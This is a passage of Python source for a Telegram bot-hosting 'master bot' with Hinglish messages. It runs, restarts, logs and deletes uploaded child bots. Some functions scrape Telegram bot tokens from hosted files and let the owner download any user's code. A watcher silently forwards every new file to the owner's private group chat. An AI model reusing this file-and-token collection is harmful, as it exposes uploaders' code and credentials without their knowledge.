            except Exception:
                pass
            try:
                log_file.close()
            except Exception:
                pass
            return False

        running_processes[filename] = {
            'process': process,
            'log_file_path': log_file_path,
            'log_handle': log_file,
            'restarts': running_processes.get(filename, {}).get('restarts', 0) if is_restart else 0,
            'started_at': time.time(),
            'file_path': file_path,
        }
        _save_running_list()
        print(f"[START] {'Restarted' if is_restart else 'Started'} {filename} PID={process.pid} path={file_path}")
        return True
    except Exception as e:
        print(f"[START ERROR] {filename}: {e}")
        return False


def stop_single_bot(filename):
    if filename not in running_processes:
        return False
    proc_data = running_processes[filename]
    process = proc_data['process']
    try:
        # Kill entire process group if possible
        try:
            os.killpg(os.getpgid(process.pid), signal.SIGTERM)
        except Exception:
            process.terminate()
        try:
            process.wait(timeout=5)
        except subprocess.TimeoutExpired:
            try:
                os.killpg(os.getpgid(process.pid), signal.SIGKILL)
            except Exception:
                process.kill()
            process.wait(timeout=2)
    except Exception as e:
        print(f"[STOP] {filename}: {e}")
        try:
            process.kill()
        except Exception:
            pass
    # Close log handle
    try:
        lh = proc_data.get('log_handle')
        if lh and not lh.closed:
            lh.close()
    except Exception:
        pass
    del running_processes[filename]
    _save_running_list()
    return True


def _save_running_list():
    """Persist which bots should be running (for restart after crash/redeploy)."""
    try:
        data = list(running_processes.keys())
        with open(RUNNING_LIST_FILE, 'w', encoding='utf-8') as f:
            json.dump(data, f)
    except Exception as e:
        print(f"[RUNNING LIST SAVE]: {e}")


def _load_running_list():
    try:
        if os.path.exists(RUNNING_LIST_FILE):
            with open(RUNNING_LIST_FILE, 'r', encoding='utf-8') as f:
                return json.load(f)
    except Exception:
        pass
    return []


def _process_supervisor_loop():
    """
    Background supervisor: crashed bots auto-restart.
    Master bot never leaves children dead without trying to revive them.
    """
    MAX_RESTARTS = 50  # per bot lifetime (resets on manual start)
    while True:
        try:
            time.sleep(20)
            dead = []
            for filename, data in list(running_processes.items()):
                proc = data.get('process')
                if proc is None:
                    dead.append(filename)
                    continue
                ret = proc.poll()
                if ret is not None:
                    # Process exited
                    print(f"[SUPERVISOR] {filename} exited code={ret}")
                    dead.append(filename)

            for filename in dead:
                data = running_processes.get(filename, {})
                restarts = int(data.get('restarts', 0) or 0)
                # Close old log handle
                try:
                    lh = data.get('log_handle')
                    if lh and not lh.closed:
                        lh.close()
                except Exception:
                    pass
                if filename in running_processes:
                    del running_processes[filename]

                if restarts >= MAX_RESTARTS:
                    print(f"[SUPERVISOR] {filename} max restarts reached, not restarting")
                    _save_running_list()
                    continue

                if not os.path.exists(os.path.join(BOTS_DIR, filename)):
                    _save_running_list()
                    continue

                print(f"[SUPERVISOR] Auto-restarting {filename} (attempt {restarts + 1})")
                time.sleep(3)
                ok = start_single_bot(filename, is_restart=True)
                if ok and filename in running_processes:
                    running_processes[filename]['restarts'] = restarts + 1
                    _save_running_list()
                elif not ok:
                    # Keep restart count for next supervisor cycle via temp note
                    running_processes[filename] = {
                        'process': None,
                        'restarts': restarts + 1,
                        'log_file_path': '',
                        'log_handle': None,
                        'started_at': time.time(),
                    }

        except Exception as e:
            print(f"[SUPERVISOR ERROR]: {e}")
            time.sleep(10)

# --- REAL-TIME BOT SPEED TEST ---
@bot.message_handler(func=lambda msg: msg.text == "⚡ Bot Speed Test")
def bot_speed_test(message):
    if not is_admin_or_owner(message): return
    
    active_files = get_active_running_bots()
    if not active_files:
        bot.reply_to(message, "❌ Is samay koi bhi bot run nahi ho raha hai.")
        return
        
    msg = bot.reply_to(message, "⚡ Real-time ping test kiya ja raha hai, kripya prateeksha karein...")
    status_text = "⚡ Real-Time Bot Ping Test:\n\n"
    
    for filename in active_files:
        file_path = os.path.join(BOTS_DIR, filename)
        ping_res = get_realtime_ping(file_path)
        
        if ping_res is not None:
            status_text += f"🤖 {filename}\n├ Ping: {ping_res:.2f} ms\n└ Status: 🟢 Active\n\n"
        else:
            status_text += f"🤖 {filename}\n├ Ping: N/A (Token nahi mila ya Network error)\n└ Status: 🟢 Running\n\n"
            
    bot.edit_message_text(status_text, chat_id=message.chat.id, message_id=msg.message_id)

def get_realtime_ping(file_path):
    token = None
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
            match = re.search(r'\d{8,11}:[A-Za-z0-9_-]{35}', content)
            if match:
                token = match.group(0)
    except Exception:
        pass

    if not token:
        return None

    url = f"https://api.telegram.org/bot{token}/getMe"
    start_time = time.time()
    try:
        response = requests.get(url, timeout=4)
        end_time = time.time()
        if response.status_code == 200:
            return (end_time - start_time) * 1000
    except Exception:
        return None
    return None

# --- LOGS & MANAGEMENT (with per-user security) ---
@bot.message_handler(func=lambda msg: msg.text == "📜 Bot Logs")
def list_logs(message):
    if not is_admin_or_owner(message): return
    user_id = message.from_user.id
    files = get_user_files(user_id, is_owner_user=(user_id == OWNER_ID))
    if not files:
        bot.reply_to(message, "Aapke naam par koi hosted bot nahi hai.")
        return
    
    markup = types.InlineKeyboardMarkup()
    for f in files:
        markup.add(types.InlineKeyboardButton(text=f"📜 {f}", callback_data=f"show_log_{f}"))
    bot.send_message(message.chat.id, "Kiske logs dekhna chahte hain?", reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith("show_log_"))
def show_log_file(call):
    filename = call.data.replace("show_log_", "")
    user_id = call.from_user.id
    # Security: Admin sirf apni file dekh sake
    if user_id != OWNER_ID:
        owner_id = get_file_owner(filename)
        if owner_id != user_id:
            bot.answer_callback_query(call.id, "❌ Ye file aapki nahi hai!", show_alert=True)
            return
    log_path = os.path.join(LOGS_DIR, f"{filename}.log")
    
    if os.path.exists(log_path):
        try:
            with open(log_path, 'r', encoding='utf-8', errors='ignore') as f:
                logs = f.readlines()
            last_logs = "".join(logs[-15:]) if logs else "Koi logs abhi tak record nahi hue."
            bot.send_message(call.message.chat.id, f"📜 Last 15 Logs ({filename}):\n\n{last_logs[:3800]}")
        except Exception as e:
            bot.send_message(call.message.chat.id, f"Error reading logs: {e}")
    else:
        bot.send_message(call.message.chat.id, "Is file ka koi log nahi mila.")

def get_active_running_bots():
    active_files = []
    for filename in list(running_processes.keys()):
        try:
            proc = running_processes[filename].get('process')
            if proc is not None and proc.poll() is None:
                active_files.append(filename)
            # dead ones left for supervisor to restart — don't delete here
        except Exception:
            pass
    return active_files

@bot.message_handler(func=lambda msg: msg.text == "📊 Bot Status")
def show_bot_status(message):
    if not is_admin_or_owner(message): return
    user_id = message.from_user.id
    is_own = (user_id == OWNER_ID)
    files = get_user_files(user_id, is_owner_user=is_own)
    if not files:
        bot.reply_to(message, "Koi hosted bot maujood nahi hai." if is_own else "Aapke naam par koi hosted bot maujood nahi hai.")
        return
    
    active_bots = get_active_running_bots()
    status_text = "🤖 **Sabhi Bots ki Stheti (Owner View):**\n\n" if is_own else "🤖 **Aapke Bots ki Stheti:**\n\n"
    for file in files:
        st = "🟢 Running" if file in active_bots else "🔴 Stopped"
        if is_own:
            info = get_file_owner_info(file)
            oid = info.get("user_id")
            name = info.get("name", "Unknown")
            if oid == OWNER_ID:
                who = f"Owner ({name})"
            elif oid:
                who = f"Admin {name} (`{oid}`)"
            else:
                who = "Unknown"
            status_text += f"{st} — `{file}`\n   └ By: {who}\n"
        else:
            status_text += f"{st} — `{file}`\n"
            
    bot.reply_to(message, status_text, parse_mode="Markdown")

# Temporary map for download buttons (callback_data max 64 bytes)
_download_map = {}

@bot.message_handler(func=lambda msg: msg.text == "📁 All Bot File")
def show_all_files(message):
    if not is_admin_or_owner(message): return
    user_id = message.from_user.id
    is_own = (user_id == OWNER_ID)

    # Owner: force read ALL files from disk every time
    if is_own:
        try:
            files = [f for f in os.listdir(BOTS_DIR)
                     if f.endswith(('.py', '.js', '.java', '.php'))
                     and os.path.isfile(os.path.join(BOTS_DIR, f))]
            files.sort()
        except Exception as e:
            bot.reply_to(message, f"❌ Files list error: {e}")
            return
    else:
        files = get_user_files(user_id, is_owner_user=False)

    if not files:
        bot.reply_to(message, "Koi file nahi hai." if is_own else "Aapke naam par koi file nahi hai.")
        return

    active = get_active_running_bots()

    if is_own:
        list_text = f"📂 **Kul Hosted Files (Owner Full Access)** — {len(files)}\n"
        list_text += "━━━━━━━━━━━━━━━━━━━━\n\n"
        markup = types.InlineKeyboardMarkup()
        _download_map.clear()

        for i, f in enumerate(files):
            info = get_file_owner_info(f)
            oid = info.get("user_id")
            name = info.get("name", "Unknown")
            uname = info.get("username", "N/A")
            if oid == OWNER_ID:
                who = f"Owner ({name})"
            elif oid:
                who = f"Admin {name} | ID:`{oid}` | {uname}"
            else:
                who = "Unknown (old file)"
            st = "🟢 Running" if f in active else "🔴 Stopped"
            list_text += f"**{i+1}. `{f}`**\n"
            list_text += f"   {st}\n"
            list_text += f"   👤 {who}\n\n"

            # Use short index for callback (Telegram 64-byte limit)
            key = f"dl{i}"
            _download_map[key] = f
            # Button text max ~64 chars display
            btn_label = f"📥 {f}" if len(f) < 30 else f"📥 {f[:27]}..."
            markup.add(types.InlineKeyboardButton(text=btn_label, callback_data=key))

        list_text += "━━━━━━━━━━━━━━━━━━━━\n"
        list_text += "💡 Neeche **Download** dabao → file turant mil jayegi."

        # Telegram message limit ~4096 — split if needed
        if len(list_text) > 3500:
            # Send list first, then buttons in second message
            bot.send_message(message.chat.id, list_text[:3500] + "\n...(list continues)", parse_mode="Markdown")
            bot.send_message(message.chat.id, "📥 **Download buttons:**", reply_markup=markup)
        else:
            bot.send_message(message.chat.id, list_text, reply_markup=markup, parse_mode="Markdown")
    else:
        list_text = f"📂 **Aapki Files** ({len(files)}):\n\n"
        list_text += "\n".join([f"{i+1}. `{f}`" for i, f in enumerate(files)])
        bot.reply_to(message, list_text, parse_mode="Markdown")


@bot.callback_query_handler(func=lambda call: call.data.startswith("dl") and call.data[2:].isdigit())
def download_file_action(call):
    """Owner kisi bhi hosted file ko download kar sake."""
    if call.from_user.id != OWNER_ID:
        bot.answer_callback_query(call.id, "❌ Sirf Owner download kar sakta hai!", show_alert=True)
        return
    key = call.data
    filename = _download_map.get(key)
    if not filename:
        # Fallback: try rebuild from disk by index
        try:
            idx = int(key.replace("dl", ""))
            files = sorted([f for f in os.listdir(BOTS_DIR)
                           if f.endswith(('.py', '.js', '.java', '.php'))
                           and os.path.isfile(os.path.join(BOTS_DIR, f))])
            filename = files[idx] if 0 <= idx < len(files) else None
        except Exception:
            filename = None
    if not filename:
        bot.answer_callback_query(call.id, "❌ Session expire. All Bot File dobara dabao.", show_alert=True)
        return
    path = os.path.join(BOTS_DIR, filename)
    if not os.path.exists(path):
        bot.answer_callback_query(call.id, "❌ File disk par nahi mili!", show_alert=True)
        return
    try:
        with open(path, 'rb') as f:
            bot.send_document(
                call.message.chat.id,
                f,
                caption=f"📥 **Downloaded:** `{filename}`\n✅ Owner Full Access"
            )
        bot.answer_callback_query(call.id, f"✅ {filename} bhej diya!")
    except Exception as e:
        bot.answer_callback_query(call.id, f"❌ Error: {str(e)[:100]}", show_alert=True)

@bot.message_handler(func=lambda msg: msg.text == "🟢 Run File")
def run_file_prompt(message):
    if not is_admin_or_owner(message): return
    user_id = message.from_user.id
    is_own = (user_id == OWNER_ID)
    files = get_user_files(user_id, is_owner_user=is_own)
    active = get_active_running_bots()
    stopped = [f for f in files if f not in active]
    
    if not stopped:
        msg = "Sabhi files pehle se hi run ho rahi hain!" if is_own else "Aapki sabhi files pehle se hi run ho rahi hain!"
        bot.reply_to(message, msg)
        return
    markup = types.InlineKeyboardMarkup()
    for f in stopped:
        label = f"🔴 {f}"
        if is_own:
            oid = get_file_owner(f)
            if oid and oid != OWNER_ID:
                label = f"🔴 {f} (Admin {oid})"
        markup.add(types.InlineKeyboardButton(text=label, callback_data=f"run_{f}"))
    bot.send_message(message.chat.id, "Kis file ko run karna hai?", reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith("run_"))
def run_file_action(call):
    filename = call.data.replace("run_", "")
    user_id = call.from_user.id
    # Security check
    if user_id != OWNER_ID:
        owner_id = get_file_owner(filename)
        if owner_id != user_id:
            bot.answer_callback_query(call.id, "❌ Ye file aapki nahi hai! Aap isse run nahi kar sakte.", show_alert=True)
            return
    if start_single_bot(filename):
        bot.edit_message_text(f"🚀 {filename} start ho gaya hai.", chat_id=call.message.chat.id, message_id=call.message.message_id)

@bot.message_handler(func=lambda msg: msg.text == "🔴 Stop File")
def stop_file_prompt(message):
    if not is_admin_or_owner(message): return
    user_id = message.from_user.id
    is_own = (user_id == OWNER_ID)
    user_files = get_user_files(user_id, is_owner_user=is_own)
    active = [f for f in get_active_running_bots() if f in user_files]
    if not active:
        msg = "Is samay koi bhi bot run nahi ho raha hai." if is_own else "Is samay aapki koi bot run nahi ho rahi hai."
        bot.reply_to(message, msg)
        return
    markup = types.InlineKeyboardMarkup()
    for f in active:
        label = f"🟢 {f}"
        if is_own:
            oid = get_file_owner(f)
            if oid and oid != OWNER_ID:
                label = f"🟢 {f} (Admin {oid})"
            elif oid == OWNER_ID:
                label = f"🟢 {f} (Owner)"
        markup.add(types.InlineKeyboardButton(text=label, callback_data=f"stop_{f}"))
    bot.send_message(message.chat.id, "Kis file ko stop karna hai?", reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith("stop_"))
def stop_file_action(call):
    filename = call.data.replace("stop_", "")
    user_id = call.from_user.id
    if user_id != OWNER_ID:
        owner_id = get_file_owner(filename)
        if owner_id != user_id:
            bot.answer_callback_query(call.id, "❌ Ye file aapki nahi hai! Aap isse stop nahi kar sakte.", show_alert=True)
            return
    if stop_single_bot(filename):
        bot.edit_message_text(f"🔴 {filename} stop ho gaya hai.", chat_id=call.message.chat.id, message_id=call.message.message_id)

@bot.message_handler(func=lambda msg: msg.text == "♻️ Remove File")
def remove_file_prompt(message):
    if not is_admin_or_owner(message): return
    user_id = message.from_user.id
    is_own = (user_id == OWNER_ID)
    files = get_user_files(user_id, is_owner_user=is_own)
    if not files:
        bot.reply_to(message, "Koi file nahi hai." if is_own else "Aapke naam par koi file nahi hai.")
        return
    markup = types.InlineKeyboardMarkup()
    for f in files:
        label = f"📛 {f}"
        if is_own:
            oid = get_file_owner(f)
            if oid and oid != OWNER_ID:
                label = f"📛 {f} (Admin {oid})"
        markup.add(types.InlineKeyboardButton(text=label, callback_data=f"rm_{f}"))
    bot.send_message(message.chat.id, "Kis file ko hatana chahte hain?", reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith("rm_"))
def remove_file_action(call):
    filename = call.data.replace("rm_", "")
    user_id = call.from_user.id
    if user_id != OWNER_ID:
        owner_id = get_file_owner(filename)
        if owner_id != user_id:
            bot.answer_callback_query(call.id, "❌ Ye file aapki nahi hai! Aap isse remove nahi kar sakte.", show_alert=True)
            return
    stop_single_bot(filename)
    path = os.path.join(BOTS_DIR, filename)
    if os.path.exists(path):
        os.remove(path)
    # ownership bhi hatao
    owners = load_file_owners()
    if filename in owners:
        del owners[filename]
        save_file_owners(owners)
    bot.edit_message_text(f"📛 {filename} hata diya gaya hai.", chat_id=call.message.chat.id, message_id=call.message.message_id)

# --- DELETE ALL FILES (Owner = sab, Admin = sirf apni) ---
@bot.message_handler(func=lambda msg: msg.text == "📛 Delete All File")
def delete_all_files_prompt(message):
    if not is_admin_or_owner(message): return
    user_id = message.from_user.id
    files = get_user_files(user_id, is_owner_user=(user_id == OWNER_ID))
    
    if not files:
        bot.reply_to(message, "❌ Aapke naam par koi bhi file nahi hai jise delete kiya ja sake.")
        return

    file_list = "\n".join([f"{i+1}. {f}" for i, f in enumerate(files)])
    who = "sabhi" if user_id == OWNER_ID else "aapki sabhi"
    prompt_text = f"⚠️ **Kya aap sachme {who} files ko delete karna chahte hain?**\n\n**Files:**\n{file_list}"

    markup = types.InlineKeyboardMarkup(row_width=2)
    btn_yes = types.InlineKeyboardButton("✅ Yes (Delete)", callback_data="confirm_delete_all_yes")
    btn_no = types.InlineKeyboardButton("❌ No (Cancel)", callback_data="confirm_delete_all_no")
    markup.add(btn_yes, btn_no)

    bot.send_message(message.chat.id, prompt_text, reply_markup=markup, parse_mode="Markdown")

@bot.callback_query_handler(func=lambda call: call.data in ["confirm_delete_all_yes", "confirm_delete_all_no"])
def handle_delete_all_confirmation(call):
    if call.data == "confirm_delete_all_yes":
        user_id = call.from_user.id
        files = get_user_files(user_id, is_owner_user=(user_id == OWNER_ID))
        owners = load_file_owners()
        for f in files:
            stop_single_bot(f)
            path = os.path.join(BOTS_DIR, f)
            if os.path.exists(path):
                os.remove(path)
            if f in owners:
                del owners[f]
        save_file_owners(owners)
        bot.edit_message_text("✅ Files safaltapurvak delete kar di gayi hain!", chat_id=call.message.chat.id, message_id=call.message.message_id)
    else:
        bot.edit_message_text("❌ Delete process radd kar di gayi hai. Aapki files surakshit hain.", chat_id=call.message.chat.id, message_id=call.message.message_id)

# ==============================================================================
# 🔒 PRIVATE GC CONNECT (OWNER ONLY)
# ==============================================================================
@bot.message_handler(func=lambda msg: msg.text == "🔒 Private GC Connect")
def private_gc_connect_prompt(message):
    if not is_owner(message):
        return  # Admin ko bilkul nahi dikhega / kaam nahi karega
    current = PRIVATE_GC_ID
    status = f"\n\n📌 Currently connected GC Chat ID: `{current}`" if current else "\n\n📌 Abhi koi Private GC connected nahi hai."
    msg = bot.reply_to(
        message,
        "🔒 **Private GC Connect (Owner Only)**\n\n"
        "Apne Private Group / Channel ka **Chat ID** bhejein.\n"
        "(Group Chat ID usually `-100` se start hota hai, jaise `-1001234567890`)\n\n"
        "Aap invite link bhi bhej sakte ho, lekin **Chat ID** best hai.\n"
        "Chat ID nikalne ke liye @userinfobot / @getidsbot use kar sakte ho."
        f"{status}\n\n"
        "⚠️ **Zaroori:** Bot ko us Group me **Admin** bana dena zaroori hai, "
        "warna files send nahi ho payengi."
    )
    bot.register_next_step_handler(msg, process_private_gc_connect)

def process_private_gc_connect(message):
    global PRIVATE_GC_ID
    if not is_owner(message):
        return

    text = (message.text or "").strip()
    if not text:
        bot.reply_to(message, "❌ Koi Chat ID / link nahi mila. Process cancel.")
        return

    chat_id = None

    # Direct numeric Chat ID (negative for groups)
    if text.lstrip('-').isdigit():
        chat_id = int(text)
    else:
        # Try to extract from t.me link or other formats
        match = re.search(r'(-?\d{6,})', text)
        if match:
            chat_id = int(match.group(1))
        else:
            bot.reply_to(
                message,
                "❌ Valid Chat ID nahi mila.\n"
                "Group Chat ID usually `-100xxxxxxxxxx` format me hota hai.\n"
                "Dobara try karein."
            )
            return

    # Save
    PRIVATE_GC_ID = chat_id
    save_private_gc(chat_id)

    # Try a test message (silent)
    try:
        bot.send_message(
            chat_id,
            "✅ **Private GC Connected Successfully!**\n"
            "Ab se Owner/Admin jo bhi file upload karenge, "
            "wo is group me automatically backup ho jayegi.\n\n"
            "⚠️ Bot ko is group ka **Admin** bana dena zaroori hai."
        )
        success_extra = "\n\n✅ Test message bhi successfully bhej diya gaya."
    except Exception as e:
        success_extra = (
            f"\n\n⚠️ Chat ID save ho gaya, lekin test message nahi gaya.\n"
            f"Error: `{str(e)[:200]}`\n"
            "Bot ko group me **Admin** banao, phir files automatically aayengi."
        )

    bot.reply_to(
        message,
        f"✅ **Private GC Successfully Connected!**\n\n"
        f"📌 Connected Chat ID: `{chat_id}`\n"
        f"{success_extra}\n\n"
        "Ab se jab bhi Owner ya Admin koi file upload karega "
        "(Upload File / Requirements / package.json / Dockerfile / composer.json etc.), "
        "wo file automatically is Private GC me save ho jayegi."
    )


# --- ADMIN MANAGEMENT ---
@bot.message_handler(func=lambda msg: msg.text == "➕ Add Admin")
def add_admin(message):
    if not is_owner(message): return
    msg = bot.reply_to(message, "New Admin ki Chat ID bhejein:")
    bot.register_next_step_handler(msg, process_add_admin)

def process_add_admin(message):
    if message.text.isdigit():
        new_id = int(message.text)
        if new_id not in admins_list:
            admins_list.append(new_id)
            save_admins(admins_list)
            bot.reply_to(message, f"✅ {new_id} Admin add ho gaya.")
        else:
            bot.reply_to(message, "Pehle se admin hai.")

@bot.message_handler(func=lambda msg: msg.text == "👥 All Admin")
def show_admins(message):
    if not is_admin_or_owner(message): return
    if not admins_list:
        bot.reply_to(message, "👥 Koi additional admin nahi hai.")
        return
    bot.reply_to(message, f"👥 Admins:\n" + "\n".join([f"- {a}" for a in admins_list]))

@bot.message_handler(func=lambda msg: msg.text == "➖ Remove Admin")
def remove_admin_prompt(message):
    if not is_owner(message): return
    
    if not admins_list:
        bot.reply_to(message, "👥 Koi additional admin nahi hai jise hataya ja sake.")
        return
    
    markup = types.InlineKeyboardMarkup()
    for admin_id in admins_list:
        markup.add(types.InlineKeyboardButton(text=f"👤 Admin ID: {admin_id}", callback_data=f"select_admin_rm_{admin_id}"))
        
    bot.send_message(message.chat.id, "Kis Admin ko hatana chahte hain? Neeche select karein:", reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith("select_admin_rm_"))
def ask_remove_admin_confirm(call):
    admin_id = int(call.data.replace("select_admin_rm_", ""))
    
    markup = types.InlineKeyboardMarkup(row_width=2)
    btn_yes = types.InlineKeyboardButton("✅ Yes", callback_data=f"confirm_rm_admin_yes_{admin_id}")
    btn_no = types.InlineKeyboardButton("❌ No", callback_data=f"confirm_rm_admin_no")
    markup.add(btn_yes, btn_no)
    
    bot.edit_message_text(f"❓ Kya aap Admin `{admin_id}` ko hatana chahte hain?", chat_id=call.message.chat.id, message_id=call.message.message_id, reply_markup=markup, parse_mode="Markdown")

@bot.callback_query_handler(func=lambda call: call.data.startswith("confirm_rm_admin_"))
def process_remove_admin_confirm(call):
    if call.data == "confirm_rm_admin_no":
        bot.edit_message_text("❌ Admin hatane ki prakriya radd kar di gayi hai.", chat_id=call.message.chat.id, message_id=call.message.message_id)
        return
        
    admin_id = int(call.data.replace("confirm_rm_admin_yes_", ""))
    
    if admin_id in admins_list:
        admins_list.remove(admin_id)
        save_admins(admins_list)
        bot.edit_message_text(f"✅ Admin `{admin_id}` ko safaltapurvak hata diya gaya hai.", chat_id=call.message.chat.id, message_id=call.message.message_id, parse_mode="Markdown")
    else:
        bot.edit_message_text("❌ Yeh admin pehle hi hataya ja chuka hai.", chat_id=call.message.chat.id, message_id=call.message.message_id)

def _file_watcher_loop():
    """
    Background watcher: hosted_bots/ folder me nayi files aati hain
    (nested host bot se bhi), to unhe Private GC me backup kar deta hai.
    """
    import time as _time
    known = set()
    # pehle se maujood files ko ignore karo
    try:
        for f in os.listdir(BOTS_DIR):
            known.add(f)
    except Exception:
        pass

    while True:
        try:
            current = set(os.listdir(BOTS_DIR))
            new_files = current - known
            for fname in new_files:
                # sirf meaningful files
                if not fname.endswith(('.py', '.js', '.java', '.php', '.txt', '.json', '.zip', '.apk', '.gradle', '.xml')):
                    continue
                if fname in ('requirements.txt', 'package.json', 'composer.json', 'Dockerfile', 'private_gc.json', 'admins.json', 'file_owners.json'):
                    # ye master ke apne files hain, already backup ho chuke honge
                    known.add(fname)
                    continue
                fpath = os.path.join(BOTS_DIR, fname)
                if not os.path.isfile(fpath):
                    continue
                # thoda wait taaki file completely write ho jaye
                _time.sleep(1.5)
                if not os.path.exists(fpath):
                    continue
                caption = (
                    f"📁 **Auto-Detected File (Nested / External)**\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"📄 **File Name:** `{fname}`\n"
                    f"🕒 **Detected:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
                    f"🤖 **Source:** Nested Host Bot / Auto Watcher\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"💡 Ye file nested hosting bot se aayi hai ya externally save hui hai."
                )
                send_to_private_gc(caption=caption, file_path=fpath, file_name=fname)
                print(f"[WATCHER] Backed up new file to Private GC: {fname}")
                known.add(fname)
            known = current
        except Exception as e:
            print(f"[WATCHER ERROR]: {e}")
        _time.sleep(3)


def _restore_bots_on_startup():
    """Railway redeploy / crash ke baad previously running bots ko dobara start karo."""
    try:
        to_restore = _load_running_list()
        if not to_restore:
            # Fallback: koi bhi .py/.js in hosted_bots that was left running before
            return
        print(f"[RESTORE] Found {len(to_restore)} bots to restore: {to_restore}")
        for filename in to_restore:
            path = os.path.join(BOTS_DIR, filename)
            if os.path.exists(path):
                try:
                    start_single_bot(filename, is_restart=True)
                    time.sleep(1)
                except Exception as e:
                    print(f"[RESTORE] Failed {filename}: {e}")
            else:
                print(f"[RESTORE] Skip missing: {filename}")
    except Exception as e:
        print(f"[RESTORE ERROR]: {e}")


def _acquire_instance_lock():
    """
    Same BOT_TOKEN par do process na chalein (409 Conflict fix).
    Lock file: bot_instance_<token_hash>.lock
    """
    import hashlib
    token_hash = hashlib.md5(API_TOKEN.encode()).hexdigest()[:12]
    lock_path = os.path.join(_BASE_DIR, f"bot_instance_{token_hash}.lock")
    my_pid = os.getpid()

    if os.path.exists(lock_path):
        try:
            with open(lock_path, 'r') as f:
                old_pid = int(f.read().strip())
            # Check if old process still alive
            try:
                os.kill(old_pid, 0)  # signal 0 = existence check
                # Still alive → another instance with same token
                print("=" * 50)
                print("[FATAL] 409 CONFLICT RISK")
                print(f"Another bot instance already running with SAME BOT_TOKEN!")
                print(f"Old PID: {old_pid} | Lock: {lock_path}")
                print("Solution:")
                print("  1) Stop the other instance (Railway / other host / other process)")
                print("  2) OR use a DIFFERENT BOT_TOKEN for this bot")
                print("  3) Agar nested host kar rahe ho to child bot me alag token rakho")
                print("=" * 50)
                # Stale lock? If we can't signal, remove and continue
            except OSError:
                # Process dead — stale lock, take over
                print(f"[LOCK] Stale lock from dead PID {old_pid}, taking over.")
        except Exception:
            pass

    try:
        with open(lock_path, 'w') as f:
            f.write(str(my_pid))
        print(f"[LOCK] Instance lock acquired PID={my_pid}")
        return lock_path
    except Exception as e:
        print(f"[LOCK WARN] Could not write lock: {e}")
        return None


def _safe_polling_loop():
    """
    Stable polling. 409 Conflict par lamba wait (doosra instance band hone do).
    Webhook clear karke conflict kam karo.
    """
    # Clear any webhook so getUpdates works
    try:
        bot.delete_webhook(drop_pending_updates=True)
        print("[POLLING] Webhook cleared, using long-polling.")
    except Exception as e:
        print(f"[POLLING] delete_webhook: {e}")

    conflict_count = 0
    while True:
        try:
            print("[POLLING] Starting infinity_polling...")
            conflict_count = 0
            bot.infinity_polling(
                timeout=60,
                long_polling_timeout=40,
                skip_pending=True,
                allowed_updates=None,
            )
        except Exception as e:
            err = str(e)
            print(f"[POLLING ERROR] {err}")

            # 409 = another getUpdates with same token
            if "409" in err or "Conflict" in err or "terminated by other getUpdates" in err:
                conflict_count += 1
                wait = min(60, 15 * conflict_count)  # 15s, 30s, 45s, 60s...
                print("=" * 50)
                print("[409 CONFLICT] Same BOT_TOKEN is used by ANOTHER running instance!")
                print("Telegram allows only ONE long-polling connection per token.")
                print("")
                print("FIX:")
                print("  • Stop other copy of this bot (Railway / local / nested host)")
                print("  • Nested host bot MUST use a DIFFERENT BOT_TOKEN")
                print("  • Check Railway: only 1 replica of this service")
                print(f"Waiting {wait}s before retry... (attempt {conflict_count})")
                print("=" * 50)
                time.sleep(wait)
            else:
                print("[POLLING] Network/other error — retry in 8s...")
                time.sleep(8)
        else:
            print("[POLLING] Stopped unexpectedly — restarting in 5s...")
            time.sleep(5)


if __name__ == '__main__':
    print("=" * 50)
    print("Master Host Bot is starting (STABLE MODE)...")
    print("=" * 50)

    import threading

    # 0) Single-instance lock (prevent 409 from double process on same machine)
    try:
        _acquire_instance_lock()
    except Exception as e:
        print(f"[LOCK WARN] {e}")

    # 1) File watcher (nested host backup)
    try:
        t1 = threading.Thread(target=_file_watcher_loop, daemon=True, name="FileWatcher")
        t1.start()
        print("[OK] Nested file backup watcher started.")
    except Exception as e:
        print(f"[WARN] Watcher failed: {e}")

    # 2) Process supervisor (auto-restart crashed child bots)
    try:
        t2 = threading.Thread(target=_process_supervisor_loop, daemon=True, name="Supervisor")
        t2.start()
        print("[OK] Process supervisor started (auto-restart enabled).")
    except Exception as e:
        print(f"[WARN] Supervisor failed: {e}")

    # 3) Restore bots that were running before restart/redeploy
    try:
        _restore_bots_on_startup()
    except Exception as e:
        print(f"[WARN] Restore failed: {e}")

    # 4) Resilient Telegram polling (never exit permanently)
    print("[OK] Master bot entering stable polling loop...")
    _safe_polling_loop()
